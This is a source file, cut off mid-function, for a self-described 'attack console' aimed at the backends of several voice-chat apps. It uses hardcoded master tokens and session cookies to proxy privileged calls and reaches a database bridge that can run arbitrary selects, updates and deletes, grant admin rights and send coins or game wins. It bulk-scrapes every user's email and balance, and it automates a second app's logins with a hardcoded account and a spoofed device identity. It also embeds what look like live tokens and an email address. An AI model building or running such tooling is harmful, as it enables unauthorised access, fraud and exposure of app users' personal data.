// Big Star attack console — local Node.js harness (zero dependencies).
// Proxies requests to https://bigstarvoice.online server-side so the browser
// never hits CORS. Static token / session / api_token are kept here.
//
// Run:  node server.mjs   (then open http://localhost:31337)

import http from 'node:http';
import { readFile } from 'node:fs/promises';
import { readFileSync, writeFileSync, appendFileSync } from 'node:fs';
import { join, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';
import { networkInterfaces } from 'node:os';
import { createHistoryBuilder } from './history.mjs';
import { createRecordTools } from './records.mjs';
import crypto from 'node:crypto';

const __dirname = dirname(fileURLToPath(import.meta.url));
const PORT = Number(process.env.PORT || 31337);
const HOST = process.env.HOST || '0.0.0.0';

const CONFIG = {
  baseUrl: process.env.DEFAULT_TARGET || 'https://bigstarvoice.online',
  userAgent: 'Dart/3.13 (dart:io)',
  masterToken: process.env.MASTER_TOKEN || 'mySuperSecretStaticToken123',
  apiToken: process.env.API_TOKEN || '817cbaeb0ef759519acf0f1727cb7c2d',
  sessionCookie: process.env.SESSION_COOKIE || 'PHPSESSID=896c8b59d3f3f120ee266f9eac1e3205',
};

// Server-side DB bridge map. Tokens never reach the browser; the console
// proxies only the actions below. The file is git-ignored.
const DB_ADMIN_FILE = join(__dirname, '.db-admin.json');
const DB_ADMIN = (() => {
  try { return JSON.parse(readFileSync(DB_ADMIN_FILE, 'utf8')); } catch { return {}; }
})();
const DB_ACTIONS = new Set([
  'ping', 'tables', 'describe', 'select', 'update', 'insert', 'delete',
  'user_bundle', 'user_save', 'user_role', 'user_badge',
  'admin_grant', 'user_ban', 'grant_plan', 'withdraw_review',
  'ranking_review', 'app_setting', 'feedback_reply', 'sync_plans', 'lookups',
  'batch_insert', 'games_list', 'game_win_send', 'game_win_logs',
  'agency_move', 'requests_list', 'request_action', 'notifications_list', 'notify_user',
  'admins_list', 'admin_create', 'admin_set_password', 'admin_set_role', 'admin_delete',
  'file_delete',
]);

async function dbAdminCall(domain, action, payload = {}) {
  const conf = DB_ADMIN[domain];
  if (!conf) throw new Error('unknown domain');
  if (!conf.url || !conf.token) throw new Error(conf.error || 'bridge not configured');
  const ctrl = new AbortController();
  const timer = setTimeout(() => ctrl.abort(), 30000);
  try {
    const res = await fetch(conf.url, {
      method: 'POST',
      headers: {
        'content-type': 'application/json',
        'x-admin-token': conf.token,
        'user-agent': CONFIG.userAgent,
      },
      body: JSON.stringify({ action, ...payload }),
      signal: ctrl.signal,
    });
    const text = await res.text();
    let data;
    try { data = JSON.parse(text); } catch { data = { ok: false, error: text.slice(0, 300) }; }
    return { status: res.status, ...data };
  } finally {
    clearTimeout(timer);
  }
}

const historyBuilder = createHistoryBuilder(dbAdminCall);
const recordTools = createRecordTools(dbAdminCall);

// Authoritative levels as the app computes them (derived from gift history).
async function apiUser(domain, userId) {
  const conf = DB_ADMIN[domain];
  if (!conf || !conf.base) return null;
  try {
    const ctrl = new AbortController();
    const timer = setTimeout(() => ctrl.abort(), 20000);
    const res = await fetch(`${conf.base}/get_user_details.php?user_id=${encodeURIComponent(userId)}&nocache=1`, {
      headers: { authorization: `Bearer ${CONFIG.masterToken}`, 'user-agent': CONFIG.userAgent },
      signal: ctrl.signal,
    });
    clearTimeout(timer);
    const j = await res.json();
    const u = j.user || {};
    return {
      gold: u.gold_coins, diamond: u.diamond_coins,
      sending: u.sending_level, receiving: u.receiving_level, wealth: u.wealth_level,
      svip: u.svip_score, totalSent: u.total_gold_sent, totalReceived: u.total_gold_received,
    };
  } catch {
    return null;
  }
}

async function dbAdminStatus() {
  const result = {};
  await Promise.all(Object.entries(DB_ADMIN).map(async ([key, conf]) => {
    if (!conf.url || !conf.token) {
      result[key] = { label: conf.label || key, base: conf.base || '', available: false, error: conf.error || 'bridge not configured' };
      return;
    }
    try {
      const r = await dbAdminCall(key, 'ping', {});
      result[key] = {
        label: conf.label || key,
        base: conf.base || '',
        available: !!r.ok,
        info: r.data || null,
        error: r.ok ? '' : (r.error || 'ping failed'),
      };
    } catch (e) {
      result[key] = { label: conf.label || key, base: conf.base || '', available: false, error: e.message || String(e) };
    }
  }));
  return result;
}


// ---- WM Live accounts (multi-account) ----
// Accounts are added from the WM Daily tab. Credentials live server-side in
// console/.wm-accounts.json (git-ignored, mode 0600) or in WM_ACCOUNTS. The
// default single account is seeded from WM_EMAIL + WM_PASSWORD/.wm-password.
const WM = {
  base: String(process.env.WM_BASE || 'https://wmlive.microdesk.tech').replace(/\/+$/, ''),
  email: process.env.WM_EMAIL || 'neverseenbefore942@gmail.com',
  userId: Number(process.env.WM_USER_ID || 9920761),
  deviceId: process.env.WM_DEVICE_ID || 'hw-ff26f5cf794a05106712c3aa22cdde0d',
  appVersion: process.env.WM_APP_VERSION || '1.0.15+18',
};
const WM_ACCOUNTS_FILE = join(__dirname, '.wm-accounts.json');

function loadWmPassword() {
  if (process.env.WM_PASSWORD) return process.env.WM_PASSWORD;
  try {
    const saved = readFileSync(join(__dirname, '.wm-password'), 'utf8').trim();
    if (saved) return saved;
  } catch {}
  return '';
}
let WM_PASSWORD = loadWmPassword();

function wmNormalize(raw) {
  if (!raw || typeof raw !== 'object') return null;
  const email = String(raw.email || '').trim();
  const password = String(raw.password || '');
  const refreshToken = String(raw.refreshToken || '');
  if (!email || (!password && !refreshToken)) return null;
  const shortId = raw.shortId !== undefined && raw.shortId !== null ? String(raw.shortId) : '';
  return {
    id: String(raw.id || shortId || email),
    label: String(raw.label || raw.username || email.split('@')[0]),
    email,
    password,
    refreshToken,
    shortId,
    username: String(raw.username || ''),
    createdAt: String(raw.createdAt || new Date().toISOString()),
  };
}

function loadWmAccounts() {
  let list = [];
  let fileLoaded = false;
  try {
    const raw = JSON.parse(readFileSync(WM_ACCOUNTS_FILE, 'utf8'));
    if (Array.isArray(raw)) {
      list = raw.map(wmNormalize).filter(Boolean);
      fileLoaded = true;
    }
  } catch {}
  if (!fileLoaded && process.env.WM_ACCOUNTS) {
    try {
      const raw = JSON.parse(process.env.WM_ACCOUNTS);
      if (Array.isArray(raw)) list = raw.map(wmNormalize).filter(Boolean);
    } catch {}
  }
  if (!fileLoaded && !list.length && WM_PASSWORD) {
    const seed = wmNormalize({
      id: String(WM.userId), label: 'm222', email: WM.email,
      password: WM_PASSWORD, shortId: String(WM.userId), username: 'm222',
    });
    if (seed) list.push(seed);
  }
  return list;
}

let wmAccounts = loadWmAccounts();
let wmRaceBusy = false;

function wmSaveAccounts() {
  try {
    writeFileSync(WM_ACCOUNTS_FILE, JSON.stringify(wmAccounts, null, 2) + '\n', { mode: 0o600 });
  } catch {}
}

function wmPublicAccount(a) {
  return {
    id: a.id,
    label: a.label,
    email: a.email,
    shortId: a.shortId || '',
    username: a.username || '',
    hasRefreshToken: !!a.refreshToken,
  };
}

function wmFindAccount(id) {
  if (!id) return wmAccounts[0] || null;
  const key = String(id);
  return wmAccounts.find(a =>
    String(a.id) === key || String(a.shortId) === key || a.email === key
  ) || null;
}

function wmHeaders(token) {
  const h = {
    'content-type': 'application/json',
    accept: 'application/json',
    'user-agent': 'Dart/3.10 (dart:io)',
    'x-platform': 'android',
    'x-app-version': WM.appVersion,
    'x-device-os': 'Android 9 (SDK 28)',
    'x-device-model': 'samsung SM-N960F',
    'x-device-id': WM.deviceId,
    'accept-language': 'en',
  };
  if (token) h.authorization = 'Bearer ' + token;
  return h;
}

async function wmRequest(path, { method = 'GET', body, token } = {}) {
  const res = await fetch(WM.base + path, {
    method,
    headers: wmHeaders(token),
    body: body !== undefined ? JSON.stringify(body) : undefined,
  });
  const text = await res.text();
  let parsed = text;
  try { parsed = JSON.parse(text); } catch {}
  return { status: res.status, body: parsed, raw: text };
}

function wmApplyUser(account, user, body) {
  const u = user || {};
  if (account.shortId && Number(u.shortId) !== Number(account.shortId)) {
    const e = new Error('Those credentials belong to a different WM account (shortId ' + u.shortId + ').');
    e.code = 'wm_wrong_account';
    throw e;
  }
  account.shortId = String(u.shortId || account.shortId || '');
  account.username = u.username || u.displayName || account.username || '';
  if (!account.label || account.label === account.email) {
    account.label = account.username || account.label;
  }
  if (body.refreshToken) account.refreshToken = String(body.refreshToken);
  if (wmAccounts.includes(account)) wmSaveAccounts();
  return {
    token: body.accessToken,
    refreshToken: body.refreshToken || account.refreshToken || '',
    user: u,
    account,
  };
}

async function wmRefresh(account) {
  if (!account.refreshToken) {
    const e = new Error('No refresh token is saved for ' + account.email + '. Update the account in the WM Daily tab.');
    e.code = 'wm_refresh_missing';
    throw e;
  }
  const r = await wmRequest('/api/auth/refresh', {
    method: 'POST',
    body: { refreshToken: account.refreshToken },
  });
  const body = r.body || {};
  if (r.status !== 200 || !body.accessToken) {
    const e = new Error(body.message || ('WM refresh failed for ' + account.email + ' (HTTP ' + r.status + ').'));
    e.code = body.code || 'wm_refresh_failed';
    e.status = r.status;
    throw e;
  }
  return wmApplyUser(account, body.user || {}, body);
}

async function wmLogin(account) {
  if (!account) {
    const e = new Error('No WM account is configured. Add one in the WM Daily tab.');
    e.code = 'wm_account_missing';
    throw e;
  }

  let passwordError = null;
  if (account.password) {
    const r = await wmRequest('/api/auth/login', {
      method: 'POST',
      body: { email: account.email, password: account.password },
    });
    const body = r.body || {};
    if (r.status === 200 && body.accessToken) {
      return wmApplyUser(account, body.user || {}, body);
    }
    passwordError = new Error(body.message || ('WM login failed for ' + account.email + ' (HTTP ' + r.status + ').'));
    passwordError.code = body.code || 'wm_login_failed';
    passwordError.status = r.status;
    if (!account.refreshToken) throw passwordError;
  }

  if (account.refreshToken) {
    try {
      return await wmRefresh(account);
    } catch (refreshError) {
      if (passwordError) {
        const e = new Error(passwordError.message + ' Refresh token also failed: ' + refreshError.message);
        e.code = passwordError.code || 'wm_login_failed';
        e.status = passwordError.status;
        throw e;
      }
      throw refreshError;
    }
  }

  if (passwordError) throw passwordError;
  const e = new Error('That WM account has no password or refresh token saved. Update it in the WM Daily tab.');
  e.code = 'wm_password_missing';
  throw e;
}

async function wmLoginById(id) {
  const account = wmFindAccount(id);
  if (!account) {
    const e = new Error('WM account not found. Refresh the account list.');
    e.code = 'wm_account_missing';
    throw e;
  }
  return wmLogin(account);
}

async function wmDailyStatus(token) {
  const r = await wmRequest('/api/daily-rewards/status', { token });
  return r.body && r.body.data ? r.body.data : null;
}

async function wmWallet(token) {
  const r = await wmRequest('/api/profile/wallet', { token });
  return (r.body && typeof r.body === 'object') ? r.body : {};
}

// ---- login page + signed session cookie ----
const AUTH_USER = process.env.CONSOLE_USER || 'admin';

function loadPassword() {
  if (process.env.CONSOLE_PASS) return process.env.CONSOLE_PASS;
  const file = join(__dirname, '.console-password');
  try {
    const saved = readFileSync(file, 'utf8').trim();
    if (saved) return saved;
  } catch {}
  const generated = crypto.randomBytes(12).toString('hex');
  try { writeFileSync(file, generated + '\n', { mode: 0o600 }); } catch {}
  console.log('No CONSOLE_PASS set — generated password: ' + generated);
  console.log('(saved to ' + file + '; set CONSOLE_PASS to override)');
  return generated;
}

function loadSecret() {
  if (process.env.SESSION_SECRET) return process.env.SESSION_SECRET;
  const file = join(__dirname, '.console-secret');
  try {
    const saved = readFileSync(file, 'utf8').trim();
    if (saved) return saved;
  } catch {}
  const generated = crypto.randomBytes(32).toString('hex');
  try { writeFileSync(file, generated + '\n', { mode: 0o600 }); } catch {}
  return generated;
}

const AUTH_PASS = loadPassword();
const SESSION_SECRET = loadSecret();
const SESSION_TTL = 7 * 24 * 3600;

// Printed on every start so a phone/Termux session can log in without hunting
// for the password file. Set CONSOLE_PASS to override the saved value.
console.log('====================================');
console.log('       BIG STAR CONSOLE LOGIN       ');
console.log('====================================');
console.log('Username: ' + AUTH_USER);
console.log('Password: ' + AUTH_PASS);
console.log('====================================');

function safeEq(a, b) {
  const x = Buffer.from(String(a));
  const y = Buffer.from(String(b));
  if (x.length !== y.length) return false;
  return crypto.timingSafeEqual(x, y);
}

function cookieValue(req, name) {
  for (const part of String(req.headers.cookie || '').split(';')) {
    const i = part.indexOf('=');
    if (i < 0) continue;
    if (part.slice(0, i).trim() === name) return decodeURIComponent(part.slice(i + 1).trim());
  }
  return '';
}

function sign(value) {
  return crypto.createHmac('sha256', SESSION_SECRET).update(value).digest('base64url');
}

function makeSession(user) {
  const payload = Buffer.from(JSON.stringify({
    u: user, exp: Math.floor(Date.now() / 1000) + SESSION_TTL,
  })).toString('base64url');
  return payload + '.' + sign(payload);
}

function readSession(req) {
  const raw = cookieValue(req, 'bs_console');
  const dot = raw.lastIndexOf('.');
  if (dot < 1) return null;
  const payload = raw.slice(0, dot);
  const sig = raw.slice(dot + 1);
  if (!safeEq(sig, sign(payload))) return null;
  try {
    const data = JSON.parse(Buffer.from(payload, 'base64url').toString());
    if (!data.exp || data.exp < Math.floor(Date.now() / 1000)) return null;
    return data;
  } catch { return null; }
}

function isHttps(req) {
  return !!(req.socket.encrypted ||
    String(req.headers['x-forwarded-proto'] || '').split(',')[0].trim() === 'https');
}

function sessionCookie(req, value, maxAge) {
  return 'bs_console=' + value + '; Path=/; HttpOnly; SameSite=Lax; Max-Age=' + maxAge +
    (isHttps(req) ? '; Secure' : '');
}

const loginHits = new Map();
function loginRateLimited(ip) {
  const now = Date.now();
  const e = loginHits.get(ip) || { n: 0, t: now };
  if (now - e.t > 10 * 60 * 1000) { e.n = 0; e.t = now; }
  e.n += 1;
  loginHits.set(ip, e);
  return e.n > 10;
}

function loginPage(error, user) {
  return `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Sign in — Big Star Console</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link href="https://fonts.googleapis.com/css2?family=Manrope:wght@600;800&family=Inter:wght@400;500;600&display=swap" rel="stylesheet">
<style>
  :root { --bg:#F3F0E8; --surface:#FFFEFA; --text:#30382F; --muted:#77796F; --accent:#B96545; --accent-h:#A5563A; --border:#E4E0D6; --err:#B64D43; }
  * { box-sizing: border-box; }
  body { margin:0; min-height:100vh; display:grid; place-items:center; background:var(--bg);
         font:400 14px/1.55 Inter, system-ui, sans-serif; color:var(--text); padding:24px; }
  .wrap { width:100%; max-width:390px; }
  .brand { display:flex; align-items:center; gap:12px; margin-bottom:22px; }
  .mark { width:40px; height:40px; border-radius:9px; background:var(--accent); display:grid; place-items:center; color:#fff; }
  .brand b { font-family:Manrope, sans-serif; font-size:16px; font-weight:800; display:block; line-height:1.2; }
  .brand span { font-size:12px; color:var(--muted); }
  .card { background:var(--surface); border:1px solid var(--border); border-radius:12px; padding:26px 24px; box-shadow:0 10px 30px rgba(48,56,47,.07); }
  h1 { font-family:Manrope, sans-serif; font-size:20px; font-weight:800; margin:0 0 4px; letter-spacing:-.3px; }
  .sub { color:var(--muted); font-size:12.5px; margin:0 0 20px; }
  label { display:block; font-size:11.5px; font-weight:600; color:#5F655B; margin:0 0 6px; }
  input { width:100%; height:40px; padding:0 12px; border:1px solid #DCD6C7; border-radius:7px;
          background:#fff; font:400 14px Inter, sans-serif; color:var(--text); }
  input:focus { outline:none; border-color:var(--accent); box-shadow:0 0 0 3px rgba(185,101,69,.13); }
  .field { margin-bottom:14px; }
  button { width:100%; height:40px; border:1px solid var(--accent); border-radius:7px; background:var(--accent);
           color:#FFF7F3; font:600 13px Inter, sans-serif; cursor:pointer; margin-top:4px; }
  button:hover { background:var(--accent-h); border-color:var(--accent-h); }
  .err { background:#F9ECEA; border:1px solid #E9CFCB; color:#94413A; border-radius:7px;
         padding:9px 11px; font-size:12.5px; margin-bottom:14px; }
  .foot { text-align:center; font-size:11px; color:#A3A599; margin-top:16px; }
</style>
</head>
<body>
  <div class="wrap">
    <div class="brand">
      <div class="mark">
        <svg width="18" height="18" viewBox="0 0 24 24" fill="currentColor" aria-hidden="true"><path d="M12 2.5l2.9 6.3 6.9.8-5.1 4.7 1.4 6.8L12 17.9 5.9 20.6l1.4-6.8L2.2 9.6l6.9-.8z"/></svg>
      </div>
      <div><b>Big Star</b><span>Administration</span></div>
    </div>
    <div class="card">
      <h1>Sign in</h1>
      <p class="sub">Enter the console credentials to continue.</p>
      ${error ? `<div class="err">${error}</div>` : ''}
      <form method="post" action="/login" autocomplete="off">
        <div class="field">
          <label for="username">Username</label>
          <input id="username" name="username" value="${user || ''}" autocomplete="username" required autofocus>
        </div>
        <div class="field">
          <label for="password">Password</label>
          <input id="password" name="password" type="password" autocomplete="current-password" required>
        </div>
        <button type="submit">Sign in</button>
      </form>
    </div>
    <div class="foot">Private console — authorised access only.</div>
  </div>
</body>
</html>`;
}

// Active upstream target. Switchable from the console header (/api/target).
const DOMAINS = [
  'https://bigstarvoice.online',
  'https://fairystarvoice.online',
  'https://kingstarvoice.online',
  'https://sukoonstar.online',
];
// Domain -> DB bridge key. One entry per install; the key must also exist in
// .db-admin.json. Never fall back to another domain: a missing key would send
// writes to the wrong database.
const DOMAIN_KEYS = {
  'https://bigstarvoice.online': 'bigstar',
  'https://fairystarvoice.online': 'fairy',
  'https://kingstarvoice.online': 'king',
  'https://sukoonstar.online': 'sukoon',
};
let TARGET = CONFIG.baseUrl;

function setTarget(v) {
  const s = String(v || '').trim().replace(/\/+$/, '');
  if (!/^https:\/\/[a-z0-9.-]+$/i.test(s)) return false;
  TARGET = s;
  return true;
}

function domainKeyFor(base = TARGET) {
  return DOMAIN_KEYS[base] || '';
}

// Forward a request to the target backend.
async function forward(path, { method = 'GET', body, form, raw, contentType, auth = 'static', cookie = false, timeout = 0 } = {}) {
  const url = TARGET + (path.startsWith('/') ? path : '/' + path);
  const headers = { 'user-agent': CONFIG.userAgent, 'accept': 'application/json' };
  if (auth === 'static') headers['authorization'] = `Bearer ${CONFIG.masterToken}`;
  if (auth === 'api') headers['authorization'] = `Bearer ${CONFIG.apiToken}`;
  if (cookie) headers['cookie'] = CONFIG.sessionCookie;

  const opts = { method, headers };
  if (form !== undefined && form !== null) {
    opts.body = new URLSearchParams(form).toString();
    headers['content-type'] = 'application/x-www-form-urlencoded';
  } else if (raw !== undefined && raw !== null) {
    // Multipart passthrough: keep the browser's boundary and binary bytes.
    opts.body = raw;
    headers['content-type'] = contentType || 'application/octet-stream';
  } else if (body !== undefined && body !== null) {
    opts.body = typeof body === 'string' ? body : JSON.stringify(body);
    headers['content-type'] = 'application/json';
  }

  let timer = null;
  if (timeout > 0) {
    const ctrl = new AbortController();
    opts.signal = ctrl.signal;
    timer = setTimeout(() => ctrl.abort(), timeout);
  }
  try {
    const res = await fetch(url, opts);
    const text = await res.text();
    let parsed = text;
    try { parsed = JSON.parse(text); } catch {}
    return { status: res.status, body: parsed, raw: text };
  } finally {
    if (timer) clearTimeout(timer);
  }
}

// ---------- gift senders: server-side user + gold balance cache ----------
// The public user list has no balance, so the loader reads every user detail
// once, sorts by gold, and caches the result. The browser only sees the cache.
const GIFT_CACHE_FILE = join(__dirname, '.gift-senders.json');
const GIFT_CACHE_TTL = 30 * 60 * 1000;
const GIFT_SENDERS = {
  users: [],
  base: '',
  loading: false,
  done: 0,
  total: 0,
  errors: 0,
  startedAt: 0,
  loadedAt: 0,
  lastError: '',
};

function loadGiftCache() {
  try {
    const raw = JSON.parse(readFileSync(GIFT_CACHE_FILE, 'utf8'));
    if (raw && raw.base === TARGET && Array.isArray(raw.users)) {
      GIFT_SENDERS.users = raw.users;
      GIFT_SENDERS.base = raw.base;
      GIFT_SENDERS.loadedAt = Number(raw.loadedAt) || 0;
      GIFT_SENDERS.total = raw.users.length;
      GIFT_SENDERS.done = raw.users.length;
    }
  } catch {}
}
loadGiftCache();

function giftSendersPayload() {
  const wrongBase = !!GIFT_SENDERS.base && GIFT_SENDERS.base !== TARGET;
  return {
    ok: true,
    loading: GIFT_SENDERS.loading,
    done: GIFT_SENDERS.done,
    total: GIFT_SENDERS.total,
    errors: GIFT_SENDERS.errors,
    loadedAt: GIFT_SENDERS.loadedAt,
    stale: wrongBase || !GIFT_SENDERS.loadedAt || Date.now() - GIFT_SENDERS.loadedAt > GIFT_CACHE_TTL,
    lastError: GIFT_SENDERS.lastError,
    users: GIFT_SENDERS.loading || wrongBase ? [] : GIFT_SENDERS.users,
  };
}

async function loadGiftSellerList() {
  const r = await forward('/coin_seller_api.php', {
    method: 'POST',
    form: { action: 'list', api_token: CONFIG.apiToken },
    auth: 'static',
    timeout: 30000,
  });
  const body = r.body || {};
  const raw = Array.isArray(body.sellers) ? body.sellers : (Array.isArray(body.merchants) ? body.merchants : []);
  const map = new Map();
  for (const s of raw) {
    const id = String(s.user_id || s.id || '').trim();
    if (!id) continue;
    map.set(id, {
      seller: true,
      sellerBalance: Number(s.coins_wallet_balance ?? s.merchant_coins ?? s.stock ?? 0) || 0,
      sellerGold: null,
      sellerDiamonds: null,
      sellerType: String(s.seller_type || ''),
      sellerStatus: String(s.seller_status || ''),
      sellerParentId: s.seller_parent_id == null ? '' : String(s.seller_parent_id),
      sellerWallet: String(s.coins_wallet_label || s.coins_wallet_key || ''),
      sellerUniqueId: String(s.unique_user_id || ''),
      sellerName: String(s.name || s.username || ''),
      sellerCountry: String(s.country || ''),
      sellerProfile: String(s.profile_url || s.profile_image || ''),
      sellerEmail: String(s.email || ''),
      agencyCoins: Number(s.agency_coins) || 0,
    });
  }

  // Seller-only accounts are not in get_all_users.php, so their normal user
  // gold is unknown. Read it by internal id so the "user gold" column and the
  // by-ID balance check agree. Keep this small: the seller list is ~20 rows.
  const entries = [...map.entries()];
  let cursor = 0;
  const worker = async () => {
    while (true) {
      const i = cursor++;
      if (i >= entries.length) return;
      const [id, seller] = entries[i];
      try {
        const bal = await forward('/User_Coins_Balance_API.php?user_id=' + encodeURIComponent(id), {
          auth: 'static',
          timeout: 15000,
        });
        const data = bal.body && bal.body.data;
        if (data) {
          seller.sellerGold = Number(data.gold_coins) || 0;
          seller.sellerDiamonds = Number(data.diamond_coins) || 0;
        }
      } catch {}
    }
  };
  await Promise.all(Array.from({ length: Math.min(5, entries.length) }, worker));
  return map;
}

function mergeSellerMap(users, sellerMap) {
  const byId = new Map(users.map(u => [String(u.id), u]));
  for (const [id, s] of sellerMap) {
    let u = byId.get(id);
    if (!u) {
      u = {
        id,
        publicId: s.sellerUniqueId || id,
        name: s.sellerName || s.sellerUniqueId || id,
        username: s.sellerName || s.sellerUniqueId || id,
        email: s.sellerEmail || '',
        country: s.sellerCountry || '',
        gender: '',
        goldCoins: 0,
        diamondCoins: 0,
        availableCoins: 0,
        merchant: 1,
        seller: true,
        sellerBalance: s.sellerBalance,
        sellerType: s.sellerType,
        sellerStatus: s.sellerStatus,
        sellerParentId: s.sellerParentId,
        sellerWallet: s.sellerWallet,
        agencyCoins: s.agencyCoins,
        isBanned: 0,
        vipLevel: 0,
        svipLevel: 0,
        sendingLevel: 0,
        receivingLevel: 0,
        totalGoldSent: 0,
        profileUrl: s.sellerProfile,
      };
      users.push(u);
      byId.set(id, u);
    } else {
      u.seller = true;
      u.merchant = 1;
      u.sellerBalance = s.sellerBalance;
      u.sellerType = s.sellerType;
      u.sellerStatus = s.sellerStatus;
      u.sellerParentId = s.sellerParentId;
      u.sellerWallet = s.sellerWallet;
      u.agencyCoins = s.agencyCoins;
      if (!u.publicId || String(u.publicId) === String(u.id)) u.publicId = s.sellerUniqueId || u.publicId;
      if (!u.name) u.name = s.sellerName;
      if (!u.username) u.username = s.sellerName;
      if (!u.email) u.email = s.sellerEmail;
      if (!u.country) u.country = s.sellerCountry;
      if (!u.profileUrl) u.profileUrl = s.sellerProfile;
    }
    if (s.sellerGold !== null && s.sellerGold !== undefined) u.goldCoins = Number(s.sellerGold) || 0;
    if (s.sellerDiamonds !== null && s.sellerDiamonds !== undefined) u.diamondCoins = Number(s.sellerDiamonds) || 0;
    u.effectiveBalance = Math.max(Number(u.goldCoins) || 0, Number(u.sellerBalance) || 0);
  }

  for (const u of users) {
    if (u.seller === undefined) u.seller = false;
    if (u.sellerBalance === undefined) u.sellerBalance = 0;
    u.effectiveBalance = Math.max(Number(u.goldCoins) || 0, Number(u.sellerBalance) || 0);
  }

  users.sort((a, b) =>
    (Number(b.effectiveBalance) || 0) - (Number(a.effectiveBalance) || 0) ||
    (Number(b.goldCoins) || 0) - (Number(a.goldCoins) || 0) ||
    String(a.name || '').localeCompare(String(b.name || ''))
  );
  return users;
}

async function loadGiftSenders({ limit = 0, force = false, concurrency = 16 } = {}) {
  if (GIFT_SENDERS.loading) return;
  if (!force && GIFT_SENDERS.base === TARGET && GIFT_SENDERS.users.length &&
      Date.now() - GIFT_SENDERS.loadedAt < GIFT_CACHE_TTL) return;

  const baseAtStart = TARGET;
  GIFT_SENDERS.base = baseAtStart;
  GIFT_SENDERS.loading = true;
  GIFT_SENDERS.done = 0;
  GIFT_SENDERS.errors = 0;
  GIFT_SENDERS.startedAt = Date.now();
  GIFT_SENDERS.lastError = '';

  try {
    let listRes = null;
    let all = [];
    for (const lim of [5000, 2000, 1000, 500]) {
      listRes = await forward('/get_all_users.php?limit=' + lim, { auth: 'static', timeout: 60000 });
      all = (listRes.body && listRes.body.users) || [];
      if (Array.isArray(all) && all.length) break;
    }
    if (!Array.isArray(all) || !all.length) throw new Error('get_all_users returned no users (HTTP ' + (listRes && listRes.status) + ').');

    const list = limit > 0 ? all.slice(0, limit) : all;
    GIFT_SENDERS.total = list.length;
    const detailed = [];
    let cursor = 0;

    const worker = async () => {
      while (true) {
        const i = cursor++;
        if (i >= list.length) return;
        const u = list[i];
        try {
          const r = await forward('/get_user_details.php?user_id=' + encodeURIComponent(u.id), { auth: 'none', timeout: 15000 });
          const d = r.body && r.body.user;
          if (d) {
            detailed.push({
              id: String(d.id || u.id),
              publicId: String(d.unique_user_id || d.new_id || u.unique_user_id || u.id),
              name: String(d.name || u.name || ''),
              username: String(d.username || d.name || u.name || ''),
              email: String(d.email || u.email || ''),
              country: String(d.country || u.country || ''),
              gender: String(d.gender || u.gender || ''),
              goldCoins: Number(d.gold_coins) || 0,
              diamondCoins: Number(d.diamond_coins) || 0,
              availableCoins: Number(d.available_coins) || 0,
              merchant: Number(d.merchant) || 0,
              sellerType: String(d.seller_type || ''),
              sellerStatus: String(d.seller_status || ''),
              isBanned: Number(d.is_banned) || 0,
              vipLevel: Number(d.vip_level) || 0,
              svipLevel: Number(d.svip_level) || 0,
              sendingLevel: Number(d.sending_level) || 0,
              receivingLevel: Number(d.receiving_level) || 0,
              totalGoldSent: Number(d.total_gold_sent) || 0,
              profileUrl: String(d.profile_url || ''),
            });
          } else {
            GIFT_SENDERS.errors++;
          }
        } catch (e) {
          GIFT_SENDERS.errors++;
        }
        GIFT_SENDERS.done++;
      }
    };

    const workers = Math.min(Math.max(1, concurrency), Math.max(1, list.length));
    await Promise.all(Array.from({ length: workers }, worker));

    let sellerMap = new Map();
    try {
      sellerMap = await loadGiftSellerList();
    } catch (e) {
      console.error('gift senders: seller wallet list failed:', e.message || String(e));
    }
    mergeSellerMap(detailed, sellerMap);

    if (TARGET !== baseAtStart) {
      GIFT_SENDERS.users = [];
      GIFT_SENDERS.base = '';
      GIFT_SENDERS.loadedAt = 0;
      GIFT_SENDERS.lastError = 'Target changed during the load; reload the module.';
      return;
    }

    GIFT_SENDERS.users = detailed;
    GIFT_SENDERS.loadedAt = Date.now();
    GIFT_SENDERS.total = detailed.length;
    GIFT_SENDERS.done = detailed.length;
    try {
      writeFileSync(GIFT_CACHE_FILE, JSON.stringify({ base: baseAtStart, loadedAt: GIFT_SENDERS.loadedAt, users: detailed }) + '\n', { mode: 0o600 });
    } catch {}
    console.log('gift senders: loaded ' + detailed.length + ' users (' + sellerMap.size + ' seller wallets) for ' + baseAtStart + ', errors ' + GIFT_SENDERS.errors);
  } catch (e) {
    GIFT_SENDERS.lastError = e.message || String(e);
    console.error('gift senders load failed:', GIFT_SENDERS.lastError);
  } finally {
    GIFT_SENDERS.loading = false;
  }
}

async function enrichGiftSellers() {
  if (GIFT_SENDERS.loading) return;
  if (!GIFT_SENDERS.users.length || GIFT_SENDERS.base !== TARGET) {
    loadGiftSenders({ force: true });
    return;
  }
  GIFT_SENDERS.loading = true;
  GIFT_SENDERS.lastError = '';
  try {
    const sellerMap = await loadGiftSellerList();
    mergeSellerMap(GIFT_SENDERS.users, sellerMap);
    GIFT_SENDERS.loadedAt = Date.now();
    GIFT_SENDERS.total = GIFT_SENDERS.users.length;
    GIFT_SENDERS.done = GIFT_SENDERS.users.length;
    try {
      writeFileSync(GIFT_CACHE_FILE, JSON.stringify({ base: GIFT_SENDERS.base, loadedAt: GIFT_SENDERS.loadedAt, users: GIFT_SENDERS.users }) + '\n', { mode: 0o600 });
    } catch {}
    console.log('gift senders: merged ' + sellerMap.size + ' seller wallets, total ' + GIFT_SENDERS.users.length);
  } catch (e) {
    GIFT_SENDERS.lastError = e.message || String(e);
    console.error('gift senders: seller merge failed:', GIFT_SENDERS.lastError);
  } finally {
    GIFT_SENDERS.loading = false;
  }
}

async function giftRoomLookup(roomId) {
  const [roomUsers, rooms] = await Promise.all([
    forward('/get_room_users.php?room_id=' + encodeURIComponent(roomId), { auth: 'none', timeout: 20000 }),
    forward('/rooms.php', { auth: 'none', timeout: 20000 }),
  ]);
  const data = (roomUsers.body && roomUsers.body.data) || {};
  const room = ((rooms.body && rooms.body.rooms) || []).find(r => String(r.id) === String(roomId)) || null;
  return {
    room,
    roomInfo: data.room_info || null,
    totalUsers: data.total_users ?? (data.users || []).length,
    seated: data.seated_users || [],
    audience: data.audience_users || [],
    users: data.users || [],
  };
}

// ---------- official ranking recon (read-only) ----------
const RANKING_CACHE = { at: 0, key: '', data: null };

async function rankingBoard({ page = 1, limit = 50, userId = '', eventKey = '', refresh = false } = {}) {
  const key = [page, limit, userId, eventKey].join('|');
  if (!refresh && RANKING_CACHE.data && RANKING_CACHE.key === key && Date.now() - RANKING_CACHE.at < 15000) {
